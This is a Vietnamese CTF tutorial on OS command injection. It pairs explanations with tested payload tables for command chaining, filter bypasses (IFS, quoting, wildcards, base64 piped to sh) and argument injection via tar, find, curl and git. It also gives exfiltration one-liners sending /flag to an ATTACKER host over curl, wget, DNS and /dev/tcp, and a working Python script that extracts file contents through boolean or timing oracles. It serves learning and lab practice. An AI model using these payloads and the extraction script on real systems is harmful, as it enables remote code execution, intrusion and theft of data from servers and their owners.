# Command Injection

Command injection (hay OS command injection) xảy ra khi ứng dụng **ghép dữ liệu của bạn vào một câu lệnh hệ điều hành** rồi chạy nó qua shell. Bạn chỉ cần nối thêm lệnh của mình vào là server chạy luôn. Đây là con đường ngắn nhất tới RCE, và trong CTF thì RCE thường đồng nghĩa với flag.

![Nối thêm lệnh vào câu lệnh của server](hinh-anh/noi-lenh.svg)

> **Môi trường đã chạy thử:** bash 5.2 và dash 0.5 trên Debian, BusyBox ash trên Alpine, PHP 8.3, Node.js 22, Python 3.12, Java 21, và `cmd.exe` trên Windows 11. Mọi payload, mọi cách vượt bộ lọc trong bảng đều đã chạy trên từng shell, kết quả ghi rõ trong bảng. Mục [Lấy flag](#lấy-flag) chạy trên một lab PHP 8.3 (Apache) giấu flag thật ở nhiều chỗ, và đã lấy ra được flag ở cả năm tình huống: thấy kết quả, chỉ thấy một dòng, bị lọc, chạy mù, không ra được Internet.

## Mục lục

- [Hiểu nhanh lỗ hổng](#hiểu-nhanh-lỗ-hổng)
- [Shell nào đang chạy lệnh của bạn?](#shell-nào-đang-chạy-lệnh-của-bạn)
- [Dấu hiệu nhận biết](#dấu-hiệu-nhận-biết)
- [Phát hiện nhanh](#phát-hiện-nhanh)
- [Các cách nối lệnh](#các-cách-nối-lệnh)
- [Khi dữ liệu nằm trong dấu nháy](#khi-dữ-liệu-nằm-trong-dấu-nháy)
- [Khi không thấy kết quả](#khi-không-thấy-kết-quả)
- [Vượt bộ lọc](#vượt-bộ-lọc)
- [Chèn tham số](#chèn-tham-số)
- [Theo từng ngôn ngữ](#theo-từng-ngôn-ngữ)
- [Máy chủ Windows](#máy-chủ-windows)
- [Lấy flag](#lấy-flag)
- [Luyện tập](#luyện-tập)
- [Tham khảo](#tham-khảo)

## Hiểu nhanh lỗ hổng

Một tính năng "kiểm tra kết nối" viết bằng PHP:

```php
system("ping -c 1 " . $_GET['ip']);
```

Bạn nhập `127.0.0.1; id`, server chạy:

```bash
ping -c 1 127.0.0.1; id
```

Dấu `;` kết thúc lệnh `ping`, và `id` là lệnh thứ hai do bạn viết. Trang hiện kết quả của cả hai lệnh.

## Shell nào đang chạy lệnh của bạn?

Đây là điều mà rất nhiều bạn bỏ qua, và là lý do nhiều payload chép trên mạng "không hiểu sao không chạy".

Hàm `system()` của PHP, `os.system()` của Python, `child_process.exec()` của Node.js đều gọi **`/bin/sh`**, không phải bash. Mà `/bin/sh` trên Debian, Ubuntu là **dash**, trên Alpine là **BusyBox ash**. Kiểm thử cho thấy `system()` của image PHP chính thức chạy bằng dash.

Nhiều mẹo vượt bộ lọc nổi tiếng (`{cat,/flag}`, `$'\x20'`, `${x,,}`) **chỉ bash mới hiểu**. Vì vậy các bảng trong trang này luôn ghi rõ mẹo nào chạy trên shell nào. Khi một mẹo không ăn thua, hãy thử bọc lệnh trong `bash -c '...'` nếu máy có bash.

## Dấu hiệu nhận biết

**Tính năng hay dính:**

- Công cụ mạng: ping, traceroute, nslookup, dig, whois, "kiểm tra trang web còn sống".
- Xử lý tệp: chuyển đổi ảnh, video, PDF; nén, giải nén; đổi tên, sao lưu.
- Tải về từ URL (bên dưới thường là `curl` hoặc `wget`), `git clone` từ URL.
- Trang quản trị có nút "chạy bảo trì", "xem log", "kiểm tra dung lượng".

**Tên tham số đáng ngờ:** `ip`, `host`, `domain`, `addr`, `cmd`, `exec`, `command`, `file`, `filename`, `path`, `dir`, `target`.

**Thông báo lỗi lộ ra shell:**

| Thông báo | Shell |
|---|---|
| `sh: 1: abc: not found` | dash |
| `/bin/sh: abc: not found`, `sh: abc: not found` | BusyBox |
| `bash: abc: command not found` | bash |
| `'abc' is not recognized as an internal or external command` | `cmd.exe` của Windows |

## Phát hiện nhanh

Dùng lệnh vô hại như `id`, `whoami`, `sleep`. Đừng dùng lệnh có thể làm hỏng bài.

| Payload | Ý nghĩa |
|---|---|
| `;id` | Nối lệnh cơ bản nhất |
| `\|id` | Đưa kết quả lệnh gốc vào lệnh của bạn |
| `\|\|id` | Chạy khi lệnh gốc thất bại, nên gửi kèm một giá trị sai: `abc\|\|id` |
| `&&id` | Chạy khi lệnh gốc thành công |
| `&id` | Lệnh gốc chạy nền, lệnh của bạn chạy ngay |
| `%0aid` | Ký tự xuống dòng, có tác dụng như `;` |
| `$(id)` và `` `id` `` | Thay thế lệnh: chạy trước, kết quả chèn vào lệnh gốc |
| `';id;'` và `";id;"` | Khi dữ liệu nằm trong dấu nháy |
| `;sleep 2` | Không thấy kết quả gì? So thời gian phản hồi với `;sleep 0` |

## Các cách nối lệnh

Kết quả kiểm thử giống nhau trên bash, dash và BusyBox:

| Ký tự | Lệnh của bạn chạy khi nào |
|---|---|
| `;` | Luôn chạy, sau lệnh gốc |
| `&&` | Chỉ khi lệnh gốc **thành công** |
| `\|\|` | Chỉ khi lệnh gốc **thất bại**. Mẹo: cố tình gửi giá trị sai để lệnh gốc lỗi |
| `\|` | Luôn chạy. Kết quả lệnh gốc trở thành đầu vào, còn kết quả lệnh của bạn hiện lên trang |
| `&` | Lệnh gốc chạy nền, lệnh của bạn chạy ngay |
| Xuống dòng `%0a` | Như `;`. Rất hay vượt được bộ lọc chỉ chặn `;`, `&`, `\|` |
| `$(...)`, `` `...` `` | Chạy trước cả lệnh gốc. Không cần ký tự nối nào |

## Khi dữ liệu nằm trong dấu nháy

Ứng dụng đôi khi bọc dữ liệu trong dấu nháy: `ping -c 1 '$ip'` hoặc `ping -c 1 "$ip"`.

- **Nháy đơn `'...'`**: shell không xử lý gì bên trong, kể cả `$()` và backtick (đã kiểm thử). Bạn phải đóng nháy trước: `'; id; '`. Dấu `'` cuối cùng mở một chuỗi mới để "đỡ" dấu nháy đóng của câu lệnh gốc.
- **Nháy kép `"..."`**: `$(id)` và `` `id` `` vẫn được chạy ngay bên trong (đã kiểm thử). Không cần đóng nháy.

## Khi không thấy kết quả

Lệnh chạy nhưng trang không in kết quả ra. Thử theo thứ tự từ dễ tới khó:

**1. Ghi kết quả vào thư mục web** rồi mở bằng trình duyệt:

```bash
;cat /flag > /var/www/html/k9x2.txt #
```

Đặt tên khó đoán và xoá tệp khi xong để người khác không nhặt được. Dấu ` #` ở cuối không thừa: thiếu nó, phần đuôi `>/dev/null` của lệnh gốc có thể đè lên chuyển hướng của bạn và tạo ra một tệp rỗng, xem [Lấy flag](#bước-1-dò-xem-flag-nằm-ở-đâu).

**2. Gửi dữ liệu ra ngoài** (out-of-band), nếu server ra được Internet:

```bash
;curl https://ATTACKER/$(base64 -w0 /flag)
;wget -qO- "https://ATTACKER/?d=$(base64 -w0 /flag)"
;nslookup $(od -An -tx1 /flag | tr -d ' \n' | cut -c1-60).ATTACKER
```

Dòng cuối gửi qua DNS: flag được đổi sang hex (vì tên miền không chứa được `{`, `}`, `=`), mỗi nhãn tên miền tối đa 63 ký tự nên chỉ lấy 60 ký tự đầu. Lệnh `od` có mặt ở cả Debian lẫn Alpine, còn `xxd` thì image Debian rút gọn thường không có.

Image Debian rút gọn (rất hay dùng cho bài Python) **không có cả `curl`, `wget`, `nc`**. Khi đó gửi dữ liệu bằng bash hoặc bằng chính Python (cả hai đã chạy thử):

```bash
;bash -c 'exec 3<>/dev/tcp/ATTACKER/80; printf "GET /$(base64 -w0 /flag) HTTP/1.0\r\nHost: ATTACKER\r\n\r\n" >&3'
;python3 -c "import urllib.request,base64;urllib.request.urlopen('http://ATTACKER/?d='+base64.b64encode(open('/flag','rb').read()).decode())"
```

**3. Dò từng ký tự bằng thời gian:**

```bash
;[ $(cut -c1 /flag) = F ] && sleep 2
;[ $(printf '%d' "'$(cut -c1 /flag)") -gt 77 ] && sleep 2
```

Dòng thứ hai lấy mã ASCII của ký tự đầu (`printf '%d' "'F"` in ra `70`) rồi so sánh lớn hơn, nhỏ hơn. Ghép với [script tìm kiếm nhị phân](../00-Phuong-Phap/05-Dua-Du-Lieu-Ra-Ngoai.md#script-dò-dữ-liệu-bằng-tìm-kiếm-nhị-phân), mỗi ký tự chỉ tốn khoảng 7 request. Cả hai dòng đều chạy trên bash, dash và BusyBox. Dùng độ trễ nhỏ (1 đến 2 giây) để không làm chậm server của người khác.

**4. Reverse shell**: xem [Sau khi có RCE](../00-Phuong-Phap/06-Sau-Khi-Co-RCE.md#reverse-shell).

## Vượt bộ lọc

Đọc phương pháp chung ở [Vượt bộ lọc](../00-Phuong-Phap/03-Vuot-Bo-Loc.md) trước. Các bảng dưới đây ghi kết quả kiểm thử trên ba shell: **bash**, **dash** (`/bin/sh` của Debian, Ubuntu) và **BusyBox** (`/bin/sh` của Alpine).

### Bị chặn dấu cách

| Thay bằng | bash | dash | BusyBox |
|---|---|---|---|
| `cat${IFS}/flag` | Có | Có | Có |
| `cat$IFS$9/flag` | Có | Có | Có |
| `cat</flag` | Có | Có | Có |
| Tab: `cat%09/flag` | Có | Có | Có |
| `{cat,/flag}` | Có | Không | Không |
| `X=$'\x20';cat${X}/flag` | Có | Không | Có |

`$IFS` là biến chứa các ký tự phân tách (dấu cách, tab, xuống dòng). `$9` là tham số thứ 9, luôn rỗng, chỉ dùng để ngắt tên biến: viết `$IFS/flag` thì được, nhưng `$IFSflag` sẽ bị hiểu là biến tên `IFSflag`.

### Bị chặn dấu gạch chéo

| Thay bằng | bash | dash | BusyBox |
|---|---|---|---|
| `cat ${PATH%%u*}flag` | Có | Có | Có |
| `cat $(echo . \| tr '!-0' '"-1')flag` | Có | Có | Có |
| `cat ${HOME:0:1}flag` | Có | Không | Có |

`${PATH%%u*}` cắt biến `PATH` (thường là `/usr/local/sbin:...`) từ chữ `u` đầu tiên, chỉ còn lại `/`. Lệnh `tr '!-0' '"-1'` dịch mỗi ký tự lên một bậc trong bảng mã, biến dấu `.` thành `/`.

### Bị chặn từ khoá (cat, flag...)

| Thay bằng | bash | dash | BusyBox |
|---|---|---|---|
| `c'a't /flag`, `c"a"t /flag` | Có | Có | Có |
| `c\at /flag` | Có | Có | Có |
| `c$@at /flag`, `c${x}at /flag` | Có | Có | Có |
| `/???/c[a]t /f*`, `/bin/ca? /fla?` | Có | Có | Có |
| `a=c;b=at;$a$b /flag` | Có | Có | Có |
| `echo Y2F0IC9mbGFn\|base64 -d\|sh` | Có | Có | Có |
| `echo 'galf/ tac'\|rev\|sh` | Có | Có | Có |
| `$(printf '\143\141\164') /flag` (bát phân) | Có | Có | Có |
| `$(printf '\x63\x61\x74') /flag` (hex) | Có | Không | Có |
| `$(echo CAT\|tr A-Z a-z) /flag` | Có | Có | Có |
| `x=CAT;${x,,} /flag` | Có | Không | Không |

Vài ghi chú:

- Dấu nháy, dấu `\`, biến rỗng (`$@`, `${x}`) đều bị shell xoá đi trước khi chạy, nên `c'a't` chính là `cat`. Bộ lọc so sánh chuỗi thô thì không nhận ra.
- Cẩn thận với ký tự đại diện quá rộng. Trên Debian, `/???/c?t` khớp cả `/bin/cat` lẫn `/bin/cut`, nên nội dung nhị phân của chương trình `cut` bị in ra trước flag. Hãy thu hẹp: `/???/c[a]t`.
- `Y2F0IC9mbGFn` là base64 của `cat /flag`. Cách này giấu được cả câu lệnh dài, kể cả reverse shell.

### Bị chặn ký tự nối lệnh

- Chặn `;`: dùng xuống dòng `%0a`, `&&`, `||`, `|`, `$()`, backtick.
- Chặn cả `$` và backtick: dùng ký tự nối kết hợp với dấu nháy và ký tự đại diện như các bảng trên.

## Chèn tham số

Có những bài lọc rất kỹ các ký tự nối lệnh (ví dụ dùng `escapeshellcmd()` của PHP, hay truyền lệnh dưới dạng danh sách), nhưng **bạn vẫn điều khiển được một tham số**. Nếu tham số đó bắt đầu bằng `-`, chương trình sẽ hiểu là một tuỳ chọn. Nhiều chương trình có tuỳ chọn đọc, ghi tệp hay chạy lệnh.

`escapeshellcmd()` thêm `\` trước `; | & $`... nhưng để nguyên `--output=/tmp/x` (đã kiểm thử), nên rất hay bị lợi dụng theo cách này.

| Chương trình | Tham số chèn thêm | Tác dụng |
|---|---|---|
| `tar` (GNU) | `--checkpoint=1 --checkpoint-action=exec=id` | Chạy lệnh (đã kiểm thử) |
| `find` | `-exec cat /flag ;` | Chạy lệnh (đã kiểm thử) |
| `curl` | `-o /var/www/html/s.php http://ATTACKER/s.txt` | Tải tệp về và ghi ra chỗ bạn chọn |
| `curl` | `file:///flag` hoặc `-d @/flag http://ATTACKER/` | Đọc tệp, hoặc gửi tệp ra ngoài |
| `wget` | `--post-file=/flag http://ATTACKER/` | Gửi tệp ra ngoài |
| `git` | `--upload-pack='touch /tmp/x'` khi `git clone`, `git ls-remote` | Chạy lệnh |

Các dòng `curl`, `wget`, `git` lấy từ GTFOBins, chưa chạy thử trong bộ kiểm thử của repo.

**Ký tự đại diện biến tên tệp thành tham số.** Một lệnh sao lưu kiểu `cd /upload && tar cf /tmp/backup.tar *` sẽ biến tên tệp thành tham số nếu tên tệp bắt đầu bằng `-`. Nếu bạn upload được tệp vào thư mục đó, hãy tạo ba tệp:

```text
run.sh                                  (nội dung: lệnh bạn muốn chạy)
--checkpoint=1                          (tệp rỗng)
--checkpoint-action=exec=sh run.sh      (tệp rỗng)
```

Dấu `*` được thay bằng danh sách tên tệp, và `tar` đọc hai tên cuối như tuỳ chọn, rồi chạy `run.sh`. Đã kiểm thử với GNU tar.

## Theo từng ngôn ngữ

| Ngôn ngữ | Hàm chạy qua shell (dễ dính) | Hàm không qua shell |
|---|---|---|
| PHP | `system`, `exec`, `shell_exec`, `passthru`, `popen`, `proc_open` với chuỗi, toán tử backtick | `proc_open` với mảng (từ PHP 7.4) |
| Python | `os.system`, `os.popen`, `subprocess.*(..., shell=True)` | `subprocess.run([...])` với danh sách |
| Node.js | `child_process.exec`, `execSync`, `spawn(..., {shell: true})` | `execFile`, `spawn` không có `shell` |
| Ruby | `` `...` ``, `%x(...)`, `system("chuỗi")`, `IO.popen("chuỗi")` | `system("ls", thamso)` với nhiều tham số |
| Java | Hiếm khi qua shell | `Runtime.exec(String)` tự tách theo dấu cách, không có shell |

Hai chi tiết đáng nhớ:

- **`exec()` của PHP chỉ trả về dòng cuối cùng** của kết quả (đã kiểm thử). Lệnh in nhiều dòng mà trang chỉ hiện một dòng thì nối thêm `| tr '\n' ' '` hoặc `| base64 -w0` để gộp lại.
- **Java `Runtime.exec(String)`** tách chuỗi theo dấu cách rồi chạy trực tiếp, nên `;` và `|` mất tác dụng. Mẹo kinh điển là để bash tự ghép lại:

  ```text
  bash -c {echo,BASE64_CỦA_LỆNH}|{base64,-d}|{bash,-i}
  ```

  Java truyền nguyên cụm `{echo,...}|{base64,-d}|{bash,-i}` (không có dấu cách) cho `bash -c`, và bash biến dấu ngoặc nhọn thành `echo ... | base64 -d | bash -i`. Đã chạy thử với Java 21: lệnh `cat /flag*` mã hoá base64 in ra flag, kèm vài dòng cảnh báo vì `bash -i` không có terminal. Hai cách ngắn hơn cũng chạy:

  ```text
  sh -c cat${IFS}/flag*
  sh -c $@|sh . echo cat /flag*
  ```

  Ở dòng đầu, Java tách được đúng ba phần `sh`, `-c`, `cat${IFS}/flag*`, rồi shell tự thay `${IFS}` bằng dấu cách và mở rộng dấu `*`. Ở dòng sau, shell ghép các phần còn lại thành `echo cat /flag*` qua `$@`, rồi chuyển cho một `sh` nữa chạy. Thiếu shell thì `Runtime.exec("cat /flag*")` báo lỗi không tìm thấy tệp tên đúng là `/flag*`.

## Máy chủ Windows

Hiếm gặp trong CTF Web nhưng nên biết. Kiểm thử với `cmd.exe` trên Windows 11:

| Mục đích | Payload | Ghi chú |
|---|---|---|
| Nối lệnh | `& whoami`, `\| whoami`, `&& whoami`, `\|\| whoami` | Ý nghĩa giống bên Linux |
| Chèn dấu mũ | `w^h^o^a^m^i` | `cmd.exe` bỏ qua dấu `^` |
| Chèn dấu nháy kép | `wh""oami` | Chỉ với chương trình bên ngoài (như `whoami.exe`), không dùng được với lệnh có sẵn của `cmd` như `ver`, `dir` |
| Lấy dấu cách | `%ProgramFiles:~10,1%` | Cắt ký tự thứ 10 của `C:\Program Files` |
| Lấy dấu `\` | `%HOMEPATH:~0,1%` | `HOMEPATH` bắt đầu bằng `\` |

Với PowerShell, nối lệnh bằng `;` và thay thế lệnh bằng `$(...)`.

## Lấy flag

Chạy được `id` mới chỉ là bằng chứng có lỗi. Mục này đi nốt hai bước còn lại: **dò** xem flag nằm ở đâu, rồi **đưa** nó ra theo cách trang chịu phản hồi.

Mọi payload dưới đây đã chạy trên một trang PHP 8.3 (Apache, `/bin/sh` là dash, user `www-data`) giấu flag thật ở tệp `/flag.txt`, một tệp tên ngẫu nhiên, một tệp gắn từ ngoài vào container, biến môi trường `FLAG` và một tệp PHP không in gì ra trang. Trang chạy lệnh kiểu `getent hosts <dữ liệu của bạn>`, nên payload bắt đầu bằng `localhost` để lệnh gốc chạy thành công. Bài của bạn dùng `ping` hay lệnh khác thì thay bằng giá trị hợp lệ tương ứng.

### Bước 1: dò xem flag nằm ở đâu

Một payload trả lời luôn bốn câu hỏi: thư mục gốc có gì, biến môi trường có flag không, các tệp tên có chữ flag chứa gì, và còn tệp flag nào nằm sâu hơn:

```text
localhost;ls -la /; env | grep -i flag; head -n 50 /flag* /app/*flag* 2>/dev/null; find / -maxdepth 4 -iname '*flag*' 2>/dev/null | grep -v -e ^/proc -e ^/sys -e ^/usr #
```

Kết quả thử lộ ra đủ cả năm chỗ cất, kể cả tệp `/internal/flag.php` của một dịch vụ nội bộ mà trang web không hề nhắc tới. Ý nghĩa từng phần được giải thích ở [Tìm và lấy flag](../00-Phuong-Phap/09-Tim-Va-Lay-Flag.md#chạy-được-lệnh-shell).

**Vì sao có ` #` ở cuối?** Lệnh gốc của ứng dụng thường có phần đuôi như ` 2>&1` hay `>/dev/null 2>&1`. Phần đuôi đó dính vào lệnh cuối cùng của bạn và **đè lên chuyển hướng bạn viết**: khi thử, `2>/dev/null` của payload không còn tác dụng, còn `;cat /flag* > /var/www/html/k9x2.txt` tạo ra một tệp rỗng. Dấu `#` biến phần đuôi thành chú thích. Kết thúc bằng `;` cũng được (đã thử), vì phần đuôi khi đó thành một lệnh rỗng chỉ có chuyển hướng. Gõ payload thẳng vào URL thì viết `#` thành `%23`, nếu không trình duyệt coi nó là phần fragment và không gửi phần sau đi.

Không có tệp nào tên chứa chữ flag thì tìm theo nội dung (thay `FLAG{` bằng định dạng flag của giải):

```text
localhost;grep -rIl 'FLAG{' /app /srv /home /var/www /opt /tmp 2>/dev/null #
```

Trước khi chọn cách đưa flag ra ngoài, xem máy có những chương trình nào:

```text
localhost;which curl wget nc python3 perl bash busybox #
```

Image `php:8.3-apache` trả về `curl`, `perl`, `bash`. Không có `wget`, `nc`, `python3`.

### Bước 2: đưa flag ra

| Trang phản hồi thế nào | Payload | Ghi chú |
|---|---|---|
| In toàn bộ kết quả | `localhost;cat /flag*` | In mọi tệp tên bắt đầu bằng `flag` ở thư mục gốc |
| Chỉ in dòng cuối (`exec()` của PHP) | `localhost;cat /flag* \| tr '\n' ' '` | Gộp mọi dòng thành một. Muốn xem kết quả nhiều dòng như `ls -la /` thì thêm `\| base64 -w0` rồi giải mã |
| Chặn dấu cách, `;`, `&`, `\|`, chữ `cat`, chữ `flag` (không phân biệt hoa thường) | `localhost%0atac${IFS}/f*` | `%0a` thay cho `;`, `${IFS}` thay dấu cách, `/f*` khỏi phải viết chữ `flag`. `head${IFS}/f*` cũng chạy |
| Như trên, cần liệt kê thư mục | `localhost%0als${IFS}-la${IFS}/` | |
| Như trên, muốn chọn đúng một tệp | `localhost%0ac'a't${IFS}/f???_*` | `c'a't` vẫn là `cat`, `f???_*` khớp `flag_...` |
| Như trên, dùng `<` thay dấu cách | `localhost%0atac</fl''ag.txt` | Phải ghi đủ tên tệp: dash **không** mở rộng `*` đứng sau `<`, nên `tac</f*` không in gì |
| Chỉ báo hai trạng thái (ví dụ "máy hoạt động" và "không tìm thấy") | `localhost && [ "$(cut -c1 /flag.txt)" = F ]` | Trạng thái "hoạt động" nghĩa là đúng. Dò cả flag bằng script bên dưới |
| Không báo gì cả | `localhost;[ "$(cut -c1 /flag.txt)" = F ] && sleep 2 #` | Đúng thì trang chậm 2 giây. Dò cả flag bằng script bên dưới |
| Không báo gì, ghi được vào thư mục web | `localhost;cat /flag* > /var/www/html/k9x2.txt #` | Mở `/k9x2.txt` để đọc, xong việc thì xoá tệp |
| Không báo gì, server ra được Internet | `localhost;curl -s http://ATTACKER/$(base64 -w0 /flag.txt) #` | Flag nằm trong đường dẫn của request, giải base64 là xong |
| Như trên, muốn lấy nhiều tệp một lúc | `localhost;cat /flag* \| curl -s --data-binary @- http://ATTACKER/ #` | Gửi trong thân POST, giữ nguyên dấu xuống dòng. `curl -d` sẽ xoá chúng làm các flag dính vào nhau |

Hai dòng dò đúng/sai và thời gian so sánh nguyên ký tự. Muốn dò nhanh bằng tìm kiếm nhị phân thì so sánh mã ASCII: `[ $(printf '%d' "'$(cut -c1 /flag.txt)") -gt 69 ]`. Lệnh `printf '%d' "'F"` in ra `70`, chạy được cả trên dash.

### Script dò từng ký tự

Script dưới đây đọc một tệp bất kỳ, mỗi ký tự khoảng 7 request. Có hai chế độ:

- `dung-sai`: trang có hai trạng thái khác nhau. Kết quả thử: đọc trọn flag 28 ký tự trong tệp tên ngẫu nhiên hết 43 giây.
- `thoi-gian`: trang giống hệt nhau, chỉ đo được thời gian. Kết quả thử: 21 ký tự hết 87 giây, vì mỗi câu trả lời "đúng" phải chờ 1 giây.

```python
import sys
import time
import requests

URL = sys.argv[1] if len(sys.argv) > 1 else "http://target/check"
TEP = sys.argv[2] if len(sys.argv) > 2 else "/flag.txt"
CHE_DO = sys.argv[3] if len(sys.argv) > 3 else "dung-sai"   # hoặc "thoi-gian"
s = requests.Session()


def dung(dieu_kien):
    """Hỏi server một câu đúng/sai bằng lệnh test của shell."""
    if CHE_DO == "dung-sai":
        r = s.get(URL, params={"ip": f"localhost && {dieu_kien}"}, timeout=10)
        time.sleep(0.2)                                  # giữ nhịp vừa phải
        return "May dang hoat dong" in r.text            # chữ chỉ hiện khi lệnh thành công, sửa theo bài
    bat_dau = time.time()
    s.get(URL, params={"ip": f"localhost;{dieu_kien} && sleep 1 #"}, timeout=10)
    return time.time() - bat_dau > 0.9


ket_qua = ""
for i in range(1, 200):
    thap, cao = 0, 127
    while thap < cao:                                    # tìm kiếm nhị phân trên mã ASCII
        giua = (thap + cao) // 2
        ky_tu = f"$(head -c {i} {TEP} | tail -c 1)"
        if dung(f"[ $(printf '%d' \"'{ky_tu}\") -gt {giua} ]"):
            thap = giua + 1
        else:
            cao = giua
    if thap == 0:                                        # gặp dấu xuống dòng hoặc hết tệp
        break
    ket_qua += chr(thap)
    print(ket_qua, flush=True)
print("Kết quả:", ket_qua)
```

Chạy: `python cmdi_do.py http://target/check /flag.txt dung-sai`. Trước khi chạy, sửa ba thứ cho đúng bài: tên tham số `ip`, giá trị hợp lệ `localhost`, và dòng chữ chỉ xuất hiện khi điều kiện đúng.

Vì sao lấy ký tự bằng `head -c i | tail -c 1` mà không dùng `cut -c i`? Vì `cut` làm việc **theo từng dòng**: tệp có hai dòng thì `cut -c5` trả về hai ký tự và phép so sánh hỏng. `head -c i` lấy `i` byte đầu của cả tệp, `tail -c 1` giữ lại byte cuối cùng, tức đúng ký tự thứ `i`. Script dừng ở dấu xuống dòng đầu tiên, vừa đủ cho flag một dòng.

Flag chỉ root đọc được, lệnh đọc tệp bị chặn hết, hay cần một phiên làm việc tương tác: xem [Sau khi có RCE](../00-Phuong-Phap/06-Sau-Khi-Co-RCE.md).

## Luyện tập

- [PortSwigger Web Security Academy: OS command injection](https://portswigger.net/web-security/os-command-injection) (5 lab, có cả blind với thời gian, ghi tệp và out-of-band).
- DVWA: mục Command Injection, ba mức Low, Medium, High với bộ lọc ngày càng chặt.
- OverTheWire Natas: các màn 9 và 10 (injection vào lệnh `grep`).
- Root-Me: "PHP - Command injection" và "Command injection - Filter bypass".

## Tham khảo

- [PayloadsAllTheThings: Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection)
- [PortSwigger: OS command injection](https://portswigger.net/web-security/os-command-injection)
- [HackTricks: Command Injection](https://hacktricks.wiki/en/pentesting-web/command-injection.html)
- [GTFOBins](https://gtfobins.org/): tuỳ chọn đọc, ghi tệp và chạy lệnh của các chương trình Linux
